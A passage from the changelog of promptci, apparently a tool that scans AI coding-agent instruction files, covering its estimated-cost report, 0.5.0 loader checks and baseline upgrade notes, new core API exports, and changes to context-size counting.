    enforce it as a scored warning, as before. `info`, the old way to quiet it, still means a
    hint;
  - **duplicate headings** ("Duplicate section heading in one file", "Overlapping section
    headings"): a heading name says nothing about the text under it. The content-based
    duplicate checks stay scored. **Upgrade note:** as `info`, these no longer fail a
    `--fail-on warning` gate.

- **Estimated cost (#349).** The scan report has a new **Estimated cost (API-equivalent)**
  section, with matching `estimatedCost` fields in `report.json`. It prices each agent's
  always-loaded instruction context per session, uncached and with cache reads, along with the
  addressable savings from the current findings. A monthly figure appears when
  `pricing.sessionsPerMonth` is set. Prices come from a bundled, dated table of vendor list prices,
  each citing its official pricing page (snapshot of 2026-12-08), or from your own rates in the
  new `pricing` block of `.promptci/config.json`. The model is `--model`, then
  `pricing.defaultModel`, then a priced `targetModel`, then one default per agent: Claude Code →
  `claude-sonnet-5-5`, Codex → `gpt-6.2-sol`, Gemini CLI → `gemini-3.1-pro-preview`. New `scan`
  flags: `--model` and `--sessions-per-month`. The figures are estimates (characters ÷ 4, rounded
  to 2 significant figures). They are informational only: they never fail a build or change the
  health score, and there is no network lookup. See
  [Docs/cli-reference.md](Docs/cli-reference.md#estimated-cost-and-the-pricing-config-key).
  A config with an invalid `pricing` block, which earlier versions ignored, is now an error.
  The section notes that its cache-read column assumes a warm cache, and names the first,
  cache-writing load's cost. It also notes that the Gemini cache-write price covers implicit
  caching only, because explicit context caching adds an hourly storage charge.

## 0.5.0

### Upgrading: new findings against an existing baseline

- **`promptci scan --baseline … --fail-on-new <severity>` can fail after this upgrade with no
  change to your files (#340).** A new loader check reports which instruction files each agent
  actually loads, with six new finding ids: `loader-claude-agents-md-not-read`,
  `loader-cursor-md-rule-ignored`, `loader-junie-guidelines-not-read`,
  `migrate-cursorrules-to-mdc`, `migrate-junie-guidelines-to-agents` and
  `migrate-claude-md-mirror`. A baseline written before 0.5.0 does not contain them, so they read
  as new:
  - `--fail-on-new warning` fails on `loader-cursor-md-rule-ignored`, a warning for a `.md` file
    in `.cursor/rules`, which Cursor's agent likely ignores (it expects `.mdc`);
  - `--fail-on-new info` fails on any of the six; the other five are `info`.

  Fix them, suppress a deliberate case with a `promptci-ignore` reason, or refresh the baseline
  with `promptci scan --update-baseline` once you have reviewed them. The GitHub Action's
  regression check (`fail_on_regression`) scans the base and head refs with the same CLI, so a
  finding on a file the base branch already has does not read as a regression there. The
  action's default `cli_version` moves to 0.5.0 with this release.
- Other detectors added since 0.4.20 can also add findings on upgrade: nested `CLAUDE.md`,
  `AGENTS.md` and `GEMINI.md` are discovered by default (#277), hidden Unicode and injection
  phrasing are checked in every instruction file (#279), MCP servers launched from unpinned
  packages or images are flagged (#280), Copilot prompt, chat mode and custom agent files are
  discovered (#278), and TypeScript, JVM, Ruby and PHP framework packs check version claims
  (#281, #282).
- **`promptci fix` with no `--issue` now renames `.junie/guidelines.md` to `.junie/AGENTS.md`**
  when Junie reads nothing else (#340). The other loader migrations (`.cursorrules` to `.mdc`,
  `.cursor/rules/*.md` to `.mdc`, removing a `CLAUDE.md` that mirrors `AGENTS.md`) run only with
  `promptci fix --issue <id>`.
- **Consumers of `applyFixRecipe` must honor `FileChange.delete` and `FileChange.create`
  (#340).** A change with `delete: true` removes the file: writing its empty `newContent`
  instead blanks it. A change with `create: true` must not overwrite an existing file.
  `promptci fix` honors both.

### Added

- **New supported `@promptci/core` exports (#340).** These are covered by the versioning policy
  above: the types `EffectiveContext`, `EffectiveAgentContext`, `EffectiveWorkingDirectory`,
  `EffectiveFile`, `IgnoredInstructionFile` and `FileMigration`, and `isOptInMigration`. Two new
  fields use them: `ScanReport.effectiveContext` (which files each agent loads, per working
  directory) and `PromptCiIssue.fileMigrations` (the file moves a loader finding proposes).
- **New internal `@promptci/core` exports (#279, #340, #341, #342).** Listed as internal in
  [Docs/core-api.md](Docs/core-api.md), so they carry no compatibility guarantee yet:
  - the loader table: `LOADER_TABLE`, `LOADER_TABLE_REVISION`, `loaderRow`,
    `loaderTableDateProblems`, `CODEX_PROJECT_DOC_MAX_BYTES`, `BUGBOT_RULE_MAX_CHARS`,
    `CLAUDE_MEMORY_SKIP_BYTES`, `buildEffectiveContext`, `LOADER_TAG`, `MIGRATION_TAG`,
    `CURSORRULES_MIGRATION_TARGET`, `AGENT_IDS`, `AGENT_LABELS`, `isKnownFileMigration`, and
    the types `LoaderRow`, `LoaderSurface`, `LoaderLimit` and `AgentId`;
  - checking one command against the repository: `checkCommand`, `checkCommandIn`,
    `CHECK_COMMAND_MAX_LENGTH`, `CHECK_COMMAND_CHECKED`, `CHECK_COMMAND_NOT_CHECKED`,
    `CHECK_COMMAND_NOTE`, and the types `CheckCommandInput`, `CheckCommandResult` and
    `CheckCommandStatus`;
  - the instruction-change gate, which compares a pull request's instruction files on the base
    and head refs and reports removed, negated or softened rules, injected text, new MCP
    servers, skill sources, agent settings, load-scope changes and unowned files:
    `diffInstructionChanges`, `INSTRUCTION_CHANGE_TAG`, `GATE_MAX_FILE_BYTES`,
    `GATE_MAX_FILES`, `HARMLESS_SETTINGS`, and the types `GateFile`, `GateLine`,
    `InstructionChangeInput`, `InstructionChangeReport`, `InstructionChangeFinding`,
    `InstructionChangeFindingKind`, `RuleChange`, `RuleChangeKind`, `RuleCategory`,
    `InjectionChange`, `McpServerChange`, `SkillSourceChange`, `SettingChange`, `ScopeChange`,
    `IncompleteCheck` and `HiddenTextRule`;
  - `detectInstructionHiddenText`.

  No export was removed or changed incompatibly. The read-only MCP server `@promptci/mcp` (#342),
  which uses `checkCommand` and `buildEffectiveContext`, is not published yet.
- **`Docs/core-api.md` documents the `@promptci/core` API (#105).** It splits the exports into
  supported ones, covered by the versioning policy above, and internal ones. No export was
  removed or moved. A test pins the export list, so a change to it must update that page.
- **`readNodeEngineVersion`, `readJsLibraryVersion` and `isBelowFloor` joined the supported
  exports (#105).** The private dashboard imports them, so they are contract in practice. They
  were listed as internal when the page was first published.

### Changed

- **Codex: the always-loaded total now counts `.agents/skills` descriptions (#319, #325).** Codex
  lists every skill in `.agents/skills` at the start of a session, so its total gains up to
  8,000 characters (about 2,000 tokens). A Codex repository with skills there can see a
  `context-bloat-total` finding appear, or move from warning to high, with no change to its
  files. The finding's fingerprint still comes from the scanned files, so a baselined warning keeps
  matching; an escalation to high is a new finding.
- **The always-loaded total counts more of what an agent loads (#330).** An `@` import chain that
  passes through a scanned file such as `README.md` now counts that file's own imports, and a
  skill description folded over several lines counts in full. Both can raise a total slightly.
  `disable-model-invocation` set to `yes`, `on` or `1` (any letter case) now counts as opting
  out, which lowers it. A Codex or Gemini CLI skill description is no longer cut at Claude Code's
  1,536-character per-entry cap, which can raise their totals.
